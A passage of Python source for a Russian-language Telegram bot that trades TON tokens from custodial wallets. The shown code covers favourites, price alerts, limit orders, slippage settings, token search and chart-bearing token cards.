    try:
        mint = extract_mint(m.text)
    except ValueError:
        await render(m.bot, chat_id, uid,
                     f"{em('cross', '❌')} <b>Адрес не распознан</b>\n\n"
                     "Нужен адрес TON-токена (48 символов) или ссылка tonviewer.", kb_cancel())
        return

    wid = STATE_DATA.get(uid, {}).get("wid")
    if not wid:
        wid = await _active_wid(uid) or wid
    if not wid:
        STATE_DATA.setdefault(uid, {})["pending"] = "buy"
        STATE_DATA.setdefault(uid, {})["mint"] = mint
        await screen_wallets(m.bot, uid, chat_id)
        return

    await show_card(m.bot, uid, chat_id, mint)


def back_btn(uid: int):
    mint = STATE_DATA.get(uid, {}).get("mint")
    return [[Btn("К токену", f"res:{mint}", "hist", "primary")]] if mint else []

async def screen_fav(bot: Bot, uid: int, chat_id: int, note: str = ""):
    def work():
        c = _conn()
        try:
            cl = ensure_client(c, uid)
            return Wt.fav_list(c, cl["id"])
        finally:
            c.close()
    rows = await asyncio.to_thread(work)
    lines = [f"{em('star','⭐')} <b>Избранное</b>", DIV]
    if note:
        lines += [note, DIV]
    if not rows:
        lines.append("<i>пока пусто — открой карту токена и нажми «В избранное»</i>")
        await render(bot, chat_id, uid, "\n".join(lines), kb_back())
        return
    kb = [[Btn(r["symbol"] or short(r["mint"], 6), f"res:{r['mint']}", "coin", "primary")] for r in rows[:10]]
    kb.append([Btn("Меню", "m:main", "home")])
    await render(bot, chat_id, uid, "\n".join(lines), InlineKeyboardMarkup(inline_keyboard=kb))

async def screen_alr(bot: Bot, uid: int, chat_id: int, note: str = ""):
    def work():
        c = _conn()
        try:
            cl = ensure_client(c, uid)
            return Wt.alert_list(c, cl["id"])
        finally:
            c.close()
    rows = await asyncio.to_thread(work)
    names = {"above": "цена выше", "below": "цена ниже", "liq": "ликвидность ниже", "mcap": "капитализация выше"}
    lines = [f"{em('bolt','⚡️')} <b>Сигналы по цене</b>", DIV]
    if note:
        lines += [note, DIV]
    if not rows:
        lines.append("<i>пока пусто — открой карту токена и нажми «Сигнал»</i>")
        await render(bot, chat_id, uid, "\n".join(lines), kb_back())
        return
    kb = []
    for r in rows[:10]:
        label = f"{r['symbol'] or short(r['mint'], 6)} · {names.get(r['kind'], r['kind'])} {r['target']:g}"
        kb.append([Btn(short(label, 34), f"alrd:{r['id']}", "cross", "danger")])
    kb.append([Btn("Меню", "m:main", "home")])
    await render(bot, chat_id, uid, "\n".join(lines) + "\n\n<i>нажми на сигнал, чтобы удалить</i>",
                 InlineKeyboardMarkup(inline_keyboard=kb))

@dp.callback_query(F.data == "m:fav")
async def cb_fav_menu(cb: CallbackQuery, state: FSMContext):
    await state.clear()
    await cb.answer()
    await screen_fav(cb.bot, cb.from_user.id, cb.message.chat.id)

@dp.callback_query(F.data == "m:alr")
async def cb_alr_menu(cb: CallbackQuery, state: FSMContext):
    await state.clear()
    await cb.answer()
    await screen_alr(cb.bot, cb.from_user.id, cb.message.chat.id)

@dp.callback_query(F.data.startswith("fav:"))
async def cb_fav(cb: CallbackQuery):
    uid = cb.from_user.id
    mint = cb.data[4:]
    def work():
        c = _conn()
        try:
            cl = ensure_client(c, uid)
            return Wt.fav_toggle(c, cl["id"], mint)
        finally:
            c.close()
    on = await asyncio.to_thread(work)
    await cb.answer("в избранном" if on else "убрал из избранного")
    await show_card(cb.bot, uid, cb.message.chat.id, mint)

@dp.callback_query(F.data.startswith("alrd:"))
async def cb_ald(cb: CallbackQuery):
    def work():
        c = _conn()
        try:
            cl = ensure_client(c, cb.from_user.id)
            Wt.alert_del(c, cl["id"], int(cb.data[5:]))
        finally:
            c.close()
    await asyncio.to_thread(work)
    await cb.answer("удалён")
    await screen_alr(cb.bot, cb.from_user.id, cb.message.chat.id, "удалено")

@dp.callback_query(F.data.startswith("alr:"))
async def cb_alr(cb: CallbackQuery):
    await cb.answer()
    mint = cb.data[4:]
    if await chain_guard(cb, mint):
        return
    STATE_DATA.setdefault(cb.from_user.id, {})["alert_mint"] = mint
    kb = InlineKeyboardMarkup(inline_keyboard=[
        [Btn("Цена выше", "alrk:above", "buy", "success"), Btn("Цена ниже", "alrk:below", "sell", "danger")],
        [Btn("Ликвидность ниже", "alrk:liq", "coin", "primary")],
        [Btn("Капитализация выше", "alrk:mcap", "star", "primary")],
        *back_btn(cb.from_user.id),
    [Btn("Мои сигналы", "m:alr", "bolt", "primary")]])
    await render(cb.bot, cb.message.chat.id, cb.from_user.id,
                 f"{em('bolt','⚡️')} <b>Новое условие</b>\n{DIV}\nВыбери условие — пришлю, когда сработает.",
                 kb)

@dp.callback_query(F.data.startswith("alrk:"))
async def cb_alrk(cb: CallbackQuery, state: FSMContext):
    await cb.answer()
    kind = cb.data[5:]
    STATE_DATA.setdefault(cb.from_user.id, {})["alert_kind"] = kind
    await state.set_state(S.alert_val)
    hint = {"above": "цену в $, выше которой сигналить",
            "below": "цену в $, ниже которой сигналить",
            "liq": "ликвидность в $, ниже которой сигналить",
            "mcap": "капитализацию в $, выше которой сигналить"}.get(kind, "значение")
    await render(cb.bot, cb.message.chat.id, cb.from_user.id,
                 f"{em('bolt','⚡️')} <b>Значение</b>\n\nВведи {hint}.",
                 InlineKeyboardMarkup(inline_keyboard=back_btn(cb.from_user.id) + [
                     [Btn("Отмена", "m:main", "cross", "primary")]]))

@dp.message(S.alert_val, ~F.text.startswith("/"))
async def st_alert_val(m: Message, state: FSMContext):
    try:
        await m.delete()
    except Exception:
        pass
    uid, chat_id = m.from_user.id, m.chat.id
    d = STATE_DATA.get(uid, {})
    mint, kind = d.get("alert_mint"), d.get("alert_kind")
    if not (mint and kind):
        await state.clear()
        await screen_main(m.bot, uid, chat_id, "сигнал потерялся, начни заново")
        return
    raw = (m.text or "").replace(",", ".").replace("$", "").strip()
    try:
        val = float(raw)
        if val <= 0:
            raise ValueError
    except ValueError:
        await render(m.bot, chat_id, uid, f"{em('cross','❌')} Нужно число больше нуля.", kb_cancel())
        return
    def work():
        c = _conn()
        try:
            cl = ensure_client(c, uid)
            Wt.alert_add(c, cl["id"], mint, kind, val, d.get("info", {}).get("pair", {}).get("baseToken", {}).get("symbol", "") if isinstance(d.get("info"), dict) else "")
        finally:
            c.close()
    await asyncio.to_thread(work)
    await state.clear()
    await screen_alr(m.bot, uid, chat_id, "сигнал добавлен")

async def screen_ord(bot: Bot, uid: int, chat_id: int, note: str = ""):
    def work():
        c = _conn()
        try:
            cl = ensure_client(c, uid)
            return O.list_for(c, cl["id"])
        finally:
            c.close()
    rows = await asyncio.to_thread(work)
    lines = [f"{em('set','⚙️')} <b>Лимитные ордера</b>", DIV]
    if note:
        lines += [note, DIV]
    if not rows:
        lines.append("<i>пусто — открой карту токена и нажми «Лимит»</i>")
        await render(bot, chat_id, uid, "\n".join(lines), kb_back())
        return
    kb = []
    for o in rows[:10]:
        side = "купить" if o["side"] == "buy" else "продать"
        kind = "ниже" if o["kind"] == "below" else "выше"
        amt = (f"{sol_str((o['lamports'] or 0) / LAMPORTS)} {unit_of(chain_of(uid))}"
               if o["side"] == "buy" else f"{o['pct'] or 100}%")
        label = f"{o['symbol'] or short(o['mint'], 6)} · {side} {amt} {kind} {o['target']:g}$"
        kb.append([Btn(short(label, 34), f"ordd:{o['id']}", "cross", "danger")])
    kb.append([Btn("Меню", "m:main", "home")])
    await render(bot, chat_id, uid, "\n".join(lines) + "\n\n<i>нажми, чтобы отменить</i>",
                 InlineKeyboardMarkup(inline_keyboard=kb))

async def _ord_create(bot: Bot, uid: int, chat_id: int, state: FSMContext):
    d = STATE_DATA.get(uid, {})
    mint, side, target = d.get("ord_mint"), d.get("ord_side"), d.get("ord_target")
    if not (mint and side and target):
        await state.clear()
        await screen_main(bot, uid, chat_id, "ордер потерялся, начни заново")
        return
    def work():
        c = _conn()
        try:
            cl = ensure_client(c, uid)
            rows = W.list_for(c, cl["id"])
            if not rows:
                return None
            _ch = "ton" if TI.is_ton(mint) else "sol"
            _w = next((w for w in rows if (w.get("chain") or "sol") == _ch), None)
            if _w is None:
                return None
            O.add(c, cl["id"], _w["id"], mint, side, "below" if side == "buy" else "above",
                  float(target), "", d.get("ord_lamports"), 100 if side == "sell" else None)
            return True
        finally:
            c.close()
    ok = await asyncio.to_thread(work)
    if not ok:
        await state.clear()
        await screen_need_wallet(bot, uid, chat_id, "order")
        return
    await state.clear()
    await screen_ord(bot, uid, chat_id, "ордер создан")

@dp.callback_query(F.data == "m:ord")
async def cb_ord_menu(cb: CallbackQuery, state: FSMContext):
    await state.clear()
    await cb.answer()
    await screen_ord(cb.bot, cb.from_user.id, cb.message.chat.id)

@dp.callback_query(F.data.startswith("ordd:"))
async def cb_ord_del(cb: CallbackQuery):
    def work():
        c = _conn()
        try:
            cl = ensure_client(c, cb.from_user.id)
            O.delete(c, cl["id"], int(cb.data[5:]))
        finally:
            c.close()
    await asyncio.to_thread(work)
    await cb.answer("отменён")
    await screen_ord(cb.bot, cb.from_user.id, cb.message.chat.id, "отменено")

@dp.callback_query(F.data.startswith("ord:"))
async def cb_ord(cb: CallbackQuery):
    if await chain_guard(cb, cb.data[4:]):
        return
    await cb.answer()
    STATE_DATA.setdefault(cb.from_user.id, {})["ord_mint"] = cb.data[4:]
    await render(cb.bot, cb.message.chat.id, cb.from_user.id,
                 f"{em('set','⚙️')} <b>Лимитный ордер</b>\n{DIV}\n"
                 "Выбери сторону: купить на просадке или продать на росте.",
                 InlineKeyboardMarkup(inline_keyboard=[
                     [Btn("Купить ниже", "ordk:buy", "buy", "success")],
                     [Btn("Продать выше", "ordk:sell", "sell", "danger")],
                     *back_btn(cb.from_user.id),
                    [Btn("Мои ордера", "m:ord", "set", "primary")]]))

@dp.callback_query(F.data.startswith("ordk:"))
async def cb_ordk(cb: CallbackQuery, state: FSMContext):
    await cb.answer()
    side = cb.data[5:]
    STATE_DATA.setdefault(cb.from_user.id, {})["ord_side"] = side
    await state.set_state(S.ord_price)
    await render(cb.bot, cb.message.chat.id, cb.from_user.id,
                 f"{em('set','⚙️')} <b>Цена срабатывания</b>\n\nВведи цену в $, "
                 + ("ниже которой покупать." if side == "buy" else "выше которой продавать."),
                 InlineKeyboardMarkup(inline_keyboard=back_btn(cb.from_user.id) + [
                     [Btn("Отмена", "m:main", "cross", "primary")]]))

@dp.message(S.ord_price, ~F.text.startswith("/"))
async def st_ord_price(m: Message, state: FSMContext):
    try:
        await m.delete()
    except Exception:
        pass
    uid, chat_id = m.from_user.id, m.chat.id
    d = STATE_DATA.get(uid, {})
    if not d.get("ord_mint") or not d.get("ord_side"):
        await state.clear()
        await screen_main(m.bot, uid, chat_id, "ордер потерялся, начни заново")
        return
    try:
        price = float((m.text or "").replace(",", ".").replace("$", "").strip())
        if price <= 0:
            raise ValueError
    except ValueError:
        await render(m.bot, chat_id, uid, f"{em('cross','❌')} Нужно число больше нуля.", kb_cancel())
        return
    d["ord_target"] = price
    if d["ord_side"] == "buy":
        await state.set_state(S.ord_amt)
        await render(m.bot, chat_id, uid,
                     f"{em('set','⚙️')} <b>Сумма</b>\n\nСколько {unit_of(chain_of(uid))} потратить при срабатывании?",
                     InlineKeyboardMarkup(inline_keyboard=back_btn(uid) + [
                         [Btn("Отмена", "m:main", "cross", "primary")]]))
        return
    await _ord_create(m.bot, uid, chat_id, state)

@dp.message(S.ord_amt, ~F.text.startswith("/"))
async def st_ord_amt(m: Message, state: FSMContext):
    try:
        await m.delete()
    except Exception:
        pass
    uid, chat_id = m.from_user.id, m.chat.id
    try:
        sol = float((m.text or "").replace(",", ".").strip())
        if sol <= 0:
            raise ValueError
    except ValueError:
        await render(m.bot, chat_id, uid, f"{em('cross','❌')} Нужно число больше нуля.", kb_cancel())
        return
    STATE_DATA.setdefault(uid, {})["ord_lamports"] = int(sol * LAMPORTS)
    await _ord_create(m.bot, uid, chat_id, state)

@dp.callback_query(F.data.startswith("chart:"))
async def cb_chart(cb: CallbackQuery):
    await cb.answer()
    STATE_DATA.setdefault(cb.from_user.id, {})["tf"] = cb.data[6:]
    mint = STATE_DATA.get(cb.from_user.id, {}).get("mint")
    if mint:
        await show_card(cb.bot, cb.from_user.id, cb.message.chat.id, mint)
    else:
        await screen_stale(cb.bot, cb.from_user.id, cb.message.chat.id)

@dp.callback_query(F.data.startswith("addr:"))
async def cb_addr(cb: CallbackQuery):
    await cb.answer(cb.data[5:], show_alert=True)

@dp.callback_query(F.data.startswith("cslip:"))
async def cb_cslip(cb: CallbackQuery):
    await cb.answer()
    STATE_DATA.setdefault(cb.from_user.id, {})["slip_back"] = cb.data[6:]
    rows = [[Btn("Авто", "v:slip:0", "bolt", "success")],
            [Btn(f"{v}%", f"v:slip:{v * 100}", "bolt", "primary") for v in (1, 3, 5)],
            [Btn(f"{v}%", f"v:slip:{v * 100}", "bolt", "primary") for v in (10, 20, 50)],
            [Btn("Своё значение", "slipx", "set", "primary")],
            *back_btn(cb.from_user.id)]
    await render(cb.bot, cb.message.chat.id, cb.from_user.id,
                 f"{em('bolt','⚡️')} <b>Проскальзывание</b>\n{DIV}\n"
                 "<i>Авто подбирает допуск по размеру сделки — так входит без проблем.\n"
                 "Хочешь свой — задай вручную.</i>",
                 InlineKeyboardMarkup(inline_keyboard=rows))

def _ai_quota(c, uid: int):
    cl = ensure_client(c, uid)
    if is_admin(uid):
        return 0, 10 ** 9, cl["id"]
    today = time.strftime("%Y-%m-%d")
    used = int(cl["ai_used"] or 0)
    if (cl["ai_day"] or "") != today:
        c.execute("UPDATE clients SET ai_used = 0, ai_day = ? WHERE id = ?", (today, cl["id"]))
        c.commit()
        used = 0
    if cl["active_wallet"]:
        return used, 20, cl["id"]
    return used, 5, cl["id"]


async def screen_soon(bot: Bot, uid: int, chat_id: int, addr: str = "", chain: str = ""):
    lbl = (chain_label(chain) if chain else "другая сеть").upper()
    kb = []
    if addr:
        kb.append([Btn("К графику", f"res:{addr}", "hist", "primary")])
    kb.append([Btn("Меню", "m:main", "home", "primary")])
    await render(bot, chat_id, uid,
                 f"{em('rocket','🚀')} <b>Скоро тут</b>\n{DIV}\n"
                 + (f"<code>{esc(short(addr, 12))}</code>\n" if addr else "")
                 + f"<b>{esc(lbl)}</b> · <i>пока не торгуем</i>\n{DIV}\n"
                 "<i>Смотреть и анализировать можно сколько угодно — график и цифры открыты. "
                 "А как только захочешь купить или продать, скажу: скоро тут появится торговля.</i>\n\n"
                 "<i>Терминал сейчас живёт в TON. Скоро подключим и эту сеть — "
                 "карта, сделки и ордера будут прямо тут.</i>",
                 InlineKeyboardMarkup(inline_keyboard=kb))


async def screen_stale(bot: Bot, uid: int, chat_id: int):
    await render(bot, chat_id, uid,
                 f"{em('hist','🗂')} <b>Бот забыл эту карточку</b>\n{DIV}\n"
                 "После перезапуска память очистилась, кнопки старого сообщения уже не работают.\n\n"
                 "<i>Пришли адрес токена ещё раз — карта, график и кнопки соберутся заново.</i>",
                 InlineKeyboardMarkup(inline_keyboard=[
                     [Btn("Поиск токенов", None, "bolt", "primary", None, "")],
                     [Btn("Меню", "m:main", "home")]]))



def _ton_heal(addr: str) -> str:
    try:
        c = _conn()
    except Exception:
        return addr
    try:
        row = c.execute("SELECT id, version, client_id, derivation_index, key_version,"
                        " salt, nonce, ct FROM wallets"
                        " WHERE address = ? AND COALESCE(chain, 'sol') = 'ton'",
                        (addr,)).fetchone()
        if not row:
            return addr
        try:
            if ton.balance(addr) > 0:
                return addr
        except Exception:
            return addr
        aad = wallet.aad_for(row["client_id"], row["address"], row["derivation_index"], row["key_version"])
        ph = vault.unseal(cfg.master_key, row["salt"], row["nonce"], row["ct"], aad).decode()
        alt = "v4r2" if (row["version"] or "v4r2") == "v5" else "v5"
        a2 = wallet.ton_v5_address(ph) if alt == "v5" else wallet.ton_address(ph, 0)
        if ton.balance(a2) > 0:
            c.execute("UPDATE wallets SET address = ?, version = ? WHERE id = ?", (a2, alt, row["id"]))
            c.commit()
            return a2
        return addr
    except Exception:
        return addr
    finally:
        c.close()


def _wid_chain(wid: int) -> str:
    c = _conn()
    try:
        row = c.execute("SELECT COALESCE(chain, 'sol') AS ch FROM wallets WHERE id = ?", (wid,)).fetchone()
        return row["ch"] if row else ""
    except Exception:
        return ""
    finally:
        c.close()


async def _active_wid(uid: int):
    def w():
        c = _conn()
        try:
            return ensure_client(c, uid)["active_wallet"]
        finally:
            c.close()
    try:
        return await asyncio.to_thread(w)
    except Exception:
        return None


def _sol_linked(uid: int, addr: str) -> bool:
    c = _conn()
    try:
        cl = ensure_client(c, uid)
        row = c.execute("SELECT 1 FROM wallets WHERE client_id = ? AND address = ?",
                        (cl["id"], addr)).fetchone()
        return row is not None
    except Exception:
        return True
    finally:
        c.close()


async def _wid_for(uid: int, chain: str):
    def w():
        c = _conn()
        try:
            cl = ensure_client(c, uid)
            row = c.execute(
                "SELECT id FROM wallets WHERE client_id = ? AND COALESCE(chain, 'sol') = ?"
                " ORDER BY id DESC LIMIT 1", (cl["id"], chain)).fetchone()
            return row["id"] if row else None
        finally:
            c.close()
    try:
        return await asyncio.to_thread(w)
    except Exception:
        return None


_WARM: dict = {}


async def _warm_tfs(pool: str):
    for _tf in ("5", "15", "60"):
        try:
            await asyncio.to_thread(CH.candles, pool, _tf, 80, "ton")
        except Exception:
            pass
        await asyncio.sleep(0.1)


async def _cand(pool: str, tf: str, net: str, budget: float = 4.0) -> list:
    try:
        return await asyncio.wait_for(
            asyncio.to_thread(CH.candles, pool, tf, 80, net), budget)
    except Exception:
        return []


async def _cand_resolve(mint: str, net: str) -> str:
    try:
        return await asyncio.wait_for(asyncio.to_thread(CH.resolve, mint, net), 3.0) or ""
    except Exception:
        return ""


_INFO_C: dict = {}
_CARD_C: dict = {}


def _info_cached(mint: str):
    hit = _INFO_C.get(mint)
    if hit and time.time() - hit[0] < 10:
        return hit[1]
    v = TI.fetch(mint)
    if len(_INFO_C) > 300:
        _INFO_C.clear()
    if len(_CARD_C) > 200:
        _CARD_C.clear()
    _INFO_C[mint] = (time.time(), v)
    return v


async def show_card(bot: Bot, uid: int, chat_id: int, mint: str):
    if not mint:
        await screen_stale(bot, uid, chat_id)
        return
    await render(bot, chat_id, uid, f"{em('hist', '🔎')} <b>Загружаю</b> …")
    try:
        info = await asyncio.to_thread(_info_cached, mint)
    except Exception:
        info = {}
    _cid0 = ((info.get("pair") or {}).get("chainId")) or ""
    _soon = (_cid0 != "ton") if _cid0 else (not TI.is_ton(mint))


    _pair0 = info.get("pair") or {}
    _net0 = "ton" if not _soon else _gnet(_pair0.get("chainId"))
    _tf0 = STATE_DATA.get(uid, {}).get("tf", "15")
    _pool0 = ((info.get("pair") or {}).get("pairAddress")) or ""

    async def _pre_chart():
        if not _pool0:
            return None, []
        try:
            return _pool0, await asyncio.to_thread(CH.candles, _pool0, _tf0, 80, _net0)
        except Exception:
            return None, []

    _pre = asyncio.create_task(_pre_chart())
    if chain_of(uid) != "ton":
        try:
            r = await asyncio.to_thread(Rug.evaluate, mint)
            r["score_normalised"] = r.get("score", 0)
            info["rug"] = r
        except Exception:
            pass
    STATE_DATA[uid] = {**STATE_DATA.get(uid, {}), "mint": mint, "info": info}
    STATE_DATA[uid]["force"] = False
    lines, preview = token_card(mint, info)
    lines.insert(3, f"{em('coin','\U0001FA99')} <b>{esc(chain_label(_cid0 or ('ton' if TI.is_ton(mint) else '')))}</b>")
    def _w():
        c = _conn()
        try:
            cl = ensure_client(c, uid)
            _r = c.execute("SELECT id FROM positions WHERE status = 'open' AND mint = ?"
                           " AND wallet_id IN (SELECT id FROM wallets WHERE client_id = ?)"
                           " ORDER BY id DESC LIMIT 1", (mint, cl["id"])).fetchone()
            return (Wt.fav_has(c, cl["id"], mint),
                    int(_limits(c, cl["id"]).get("slippage_bps") or 800),
                    int(_r[0]) if _r else 0)
        finally:
            c.close()
    is_fav, slip_bps, _opid = await asyncio.to_thread(_w)
    tf = STATE_DATA.get(uid, {}).get("tf", "15")
    rows = [[Btn("Купить", "card:buy", "buy", "success"), Btn("Продать", "card:sell", "sell", "danger")],
            [Btn("★" if is_fav else "☆", f"fav:{mint}", "fav", "danger" if is_fav else "primary"),
             Btn("Сигнал", f"alr:{mint}", "bell", "primary"),
             Btn("Лимит", f"ord:{mint}", "set", "primary")],
            [Btn(f"Слип {slip_bps / 100:g}%", f"cslip:{mint}", "bolt", "primary"),
             Btn("Адрес", None, "logo", "primary",
                 None, None, None, mint),
             Btn("ИИ", f"ai:{mint}", "emoji", "primary")],
            [Btn("1м" if tf != "1" else "•1м", "chart:1", "hist", "success" if tf == "1" else "primary"),
             Btn("5м" if tf != "5" else "•5м", "chart:5", "hist", "success" if tf == "5" else "primary"),
             Btn("15м" if tf != "15" else "•15м", "chart:15", "hist", "success" if tf == "15" else "primary")],
            [Btn("1ч" if tf != "60" else "•1ч", "chart:60", "hist", "success" if tf == "60" else "primary"),
             Btn("4ч" if tf != "240" else "•4ч", "chart:240", "hist", "success" if tf == "240" else "primary"),
             Btn("1д" if tf != "D" else "•1д", "chart:D", "hist", "success" if tf == "D" else "primary")],
            *token_links(mint, info.get("pair")),
            [Btn("Обновить", "card:ref", "hist", "primary"),
             Btn("Поделиться", None, "star", "success",
                 f"https://t.me/share/url?url={TI.chart_url(mint, info.get('pair'))}")],
            [Btn("Меню", "m:main", "home")]]
    tf = STATE_DATA.get(uid, {}).get("tf", "15")
    if _opid:
        rows.insert(0, [Btn("К позиции #%d" % _opid,
                            "pr:%d" % _opid, "back", "primary")])
    if _soon:
        rows.insert(0, [Btn("⏳ " + chain_label(_pair0.get("chainId")) + " · скоро", "soon:x", "rocket", "primary")])
    _kb0 = InlineKeyboardMarkup(inline_keyboard=rows)
    _hc0 = _CARD_C.get((mint, tf))
    if _hc0 and time.time() - _hc0[0] < 15:
        await render(bot, chat_id, uid, "\n".join(lines), _kb0, preview=None, img=_hc0[1])
        return
    await render(bot, chat_id, uid, "\n".join(lines), _kb0, preview=None)

    chart = ""
    net = _net0
    pl, cd = None, []
    _hc = _CARD_C.get((mint, tf))
    if _hc and time.time() - _hc[0] < 15:
        chart = _hc[1]
    else:
        try:
            pl, cd = await asyncio.wait_for(_pre, 12.0 if _net0 == "ton" else 6.0)
        except Exception:
            pl, cd = None, []
        try:
            pair = info.get("pair") or {}
            pool = pair.get("pairAddress")
            if pool:
                pc = pair.get("priceChange") or {}
                chg = float(pc.get("h24") or 0)
                tx = (pair.get("txns") or {}).get("h24") or {}
                meta = {
                    "sym": (pair.get("baseToken") or {}).get("symbol") or "?",
                    "img": (pair.get("info") or {}).get("imageUrl") or "",
                    "chg": f"{chg:+.2f}%", "chg_up": chg >= 0,
                    "fdv": TI.compact(pair.get("fdv") or 0),
                    "liq": TI.compact((pair.get("liquidity") or {}).get("usd") or 0),
                    "vol": TI.compact((pair.get("volume") or {}).get("h24") or 0),
                    "txns": str(int(tx.get("buys") or 0) + int(tx.get("sells") or 0)),
                    "h1": f"{float(pc.get('h1') or 0):+.2f}%",
                    "h6": f"{float(pc.get('h6') or 0):+.2f}%",
                }
                data = cd if (pl and pl == pool and cd) else await _cand(pool, tf, net, 12.0 if net == "ton" else 6.0)
                if len(data) < 3:
                    for alt in ("15", "60"):
                        if alt == tf:
                            continue
                        data = await _cand(pool, alt, net, 3.0)
                        if len(data) >= 3:
                            break
                if len(data) < 3:
                    alt_pool = await _cand_resolve(mint, net)
                    if alt_pool:
                        data = await asyncio.to_thread(CH.candles, alt_pool, tf, 80, net)
                chart = await asyncio.to_thread(CH.png, data, mint, tf, meta)
            else:
                _bt = (info.get("pair") or {}).get("baseToken") or {}
                meta = {"sym": _bt.get("symbol") or info.get("symbol") or "?",
                        "chg": "", "chg_up": True, "fdv": "", "liq": "", "vol": "",
                        "txns": "", "h1": "", "h6": "", "price": info.get("price") or 0}
                chart = await asyncio.to_thread(CH.png, [], mint, tf, meta)
        except Exception:
            import traceback as _tb
            with open("/tmp/chart_err.log", "a", encoding="utf-8") as _fh:
                _fh.write(_tb.format_exc() + "\n---\n")
            chart = ""

        if chart:
            _CARD_C[(mint, tf)] = (time.time(), chart)
    if pl:
        _wk = (mint, int(time.time() // 30))
        if _WARM.get(mint) != _wk:
            _WARM[mint] = _wk
            asyncio.create_task(_warm_tfs(pl))

    await render(bot, chat_id, uid, "\n".join(lines),
                 InlineKeyboardMarkup(inline_keyboard=rows), preview=None,
                 img=chart or None)

@dp.message(S.search, ~F.text.startswith("/"))
async def st_search(m: Message, state: FSMContext):
    try:
        await m.delete()
    except Exception:
        pass
    uid, chat_id = m.from_user.id, m.chat.id
    q = (m.text or "").strip()
    await render(m.bot, chat_id, uid,
                 f"{em('hist', '🔎')} <b>Ищу</b> <code>{esc(q[:40])}</code> …", kb_cancel())
    try:
        mint = extract_mint(q)
    except ValueError:
        mint = None
    if mint:
        await state.clear()
        await show_card(m.bot, uid, chat_id, mint)
        return
    rows = await asyncio.to_thread(TI.search, q, 8, chain_of(uid))
    if not rows:
        await render(m.bot, chat_id, uid,
                     f"{em('cross', '❌')} <b>Ничего не найдено</b>\n\n"
                     f"<code>{esc(q[:40])}</code> — попробуй другой тикер или адрес.", kb_cancel())
        return
    await state.clear()
    buttons = []
    for r in rows:
        sign = "+" if r["chg24"] >= 0 else ""
        label = f"{r['symbol']} · {TI.compact(r['liq'])} · {sign}{r['chg24']:.0f}%"
        buttons.append([Btn(short(label, 34), f"res:{r['mint']}", "coin", "primary")])
    buttons.append([Btn("Меню", "m:main", "home")])
    await render(m.bot, chat_id, uid,
                 f"{em('bolt', '⚡️')} <b>Поиск</b> · {len(rows)}\n{DIV}\n"
                 "<i>отсортировано по ликвидности</i>",
                 InlineKeyboardMarkup(inline_keyboard=buttons))

@dp.callback_query(F.data.startswith("res:"))
async def cb_res(cb: CallbackQuery):
    await cb.answer()
    await render(cb.bot, cb.from_user.id, cb.message.chat.id,
                 f"{em('hist', '⏳')} <b>Загружаю карточку</b> …", kb_cancel())
    await show_card(cb.bot, cb.from_user.id, cb.message.chat.id, cb.data[4:])

@dp.callback_query(F.data == "card:sell")
async def cb_card_sell(cb: CallbackQuery, state: FSMContext):
    uid, chat_id = cb.from_user.id, cb.message.chat.id
    mint = STATE_DATA.get(uid, {}).get("mint")
    if await chain_guard(cb, mint):
        return
    if not mint:
        await cb.answer("начни заново")
        return await screen_main(cb.bot, uid, chat_id)
    await cb.answer()
    def work():
        c = _conn()
        try:
            return [dict(r) for r in _open_rows(c, uid) if r["mint"] == mint]
        finally:
            c.close()
    rows = await asyncio.to_thread(work)
    if not rows:
        return await render(cb.bot, chat_id, uid,
            f"{em('cross','❌')} <b>Нет позиций</b>\n{DIV}\n"
            "<i>по этому токену открытых позиций нет</i>",
            InlineKeyboardMarkup(inline_keyboard=[
                [Btn("К карточке", "card:ref", "back", "primary")],
                [Btn("Меню", "m:main", "home", "primary")]]))
    if len(rows) == 1:
        pid = rows[0]["id"]
        STATE_DATA.setdefault(uid, {})["pos_id"] = pid
        return await render(cb.bot, chat_id, uid,
            f"{em('sell','🔴')} <b>Позиция #{pid}</b>\n{DIV}\n<b>Сколько продаём?</b>\n"
            "<i>частичный выход оставляет остаток под стоп и тейк</i>",
            InlineKeyboardMarkup(inline_keyboard=[
                [Btn("25%", "sp:25", None, "primary"), Btn("50%", "sp:50", None, "primary")],
                [Btn("100%", "sp:100", "sell", "danger")],
                [Btn("К карточке", "card:ref", "back", "primary")]]))
    kb_rows = [[Btn(f"#{r['id']} {short(r['mint'], 4)}", f"p:{r['id']}", "pos", "primary")] for r in rows]
    kb_rows.append([Btn("К карточке", "card:ref", "back", "primary")])
    await render(cb.bot, chat_id, uid,
                 f"{em('sell','🔴')} <b>Позиции по токену</b>\n{DIV}\n<i>выбери позицию</i>",
                 InlineKeyboardMarkup(inline_keyboard=kb_rows))


@dp.callback_query(F.data == "card:ref")
async def cb_card_ref(cb: CallbackQuery):
    await cb.answer()
    mint = STATE_DATA.get(cb.from_user.id, {}).get("mint")
    if mint:
        await show_card(cb.bot, cb.from_user.id, cb.message.chat.id, mint)
    else:
        await screen_stale(cb.bot, cb.from_user.id, cb.message.chat.id)

async def chain_guard(cb: CallbackQuery, mint: str) -> bool:
    if not mint or TI.is_ton(mint):
        return False
    info = (STATE_DATA.get(cb.from_user.id, {}) or {}).get("info") or {}
    cid = ((info.get("pair") or {}).get("chainId")) or ""
    try:
        await cb.answer()
    except Exception:
        pass
    await screen_soon(cb.bot, cb.from_user.id, cb.message.chat.id, mint, cid)
    return True


@dp.callback_query(F.data == "soon:x")
async def cb_soon_x(cb: CallbackQuery):
    mint = STATE_DATA.get(cb.from_user.id, {}).get("mint") or ""
    info = (STATE_DATA.get(cb.from_user.id, {}) or {}).get("info") or {}
    cid = ((info.get("pair") or {}).get("chainId")) or ""
    await cb.answer()
    await screen_soon(cb.bot, cb.from_user.id, cb.message.chat.id, mint, cid)


@dp.callback_query(F.data == "card:buy")
async def cb_card_buy(cb: CallbackQuery, state: FSMContext):
    uid, chat_id = cb.from_user.id, cb.message.chat.id
    mint = STATE_DATA.get(uid, {}).get("mint")
    if await chain_guard(cb, mint):
        return
    if not mint:
        await cb.answer()
        await screen_stale(cb.bot, uid, chat_id)
        return
    await cb.answer()
    if not await has_wallet(uid):
        STATE_DATA.setdefault(uid, {})["pending"] = "buy"
        await screen_need_wallet(cb.bot, uid, chat_id, "buy")
        return

    def work():
        c = _conn()
        try:
            cl = ensure_client(c, uid)
            return W.list_for(c, cl["id"])
        finally:
            c.close()

    rows = await asyncio.to_thread(work)
    if not rows:
        await screen_need_wallet(cb.bot, uid, chat_id, "buy")
        return
    cur = STATE_DATA.get(uid, {}).get("wid")
    if not any(w["id"] == cur for w in rows):
        cur = await _active_wid(uid)
        if cur:
            STATE_DATA.setdefault(uid, {})["wid"] = cur
    if not any(w["id"] == cur for w in rows):
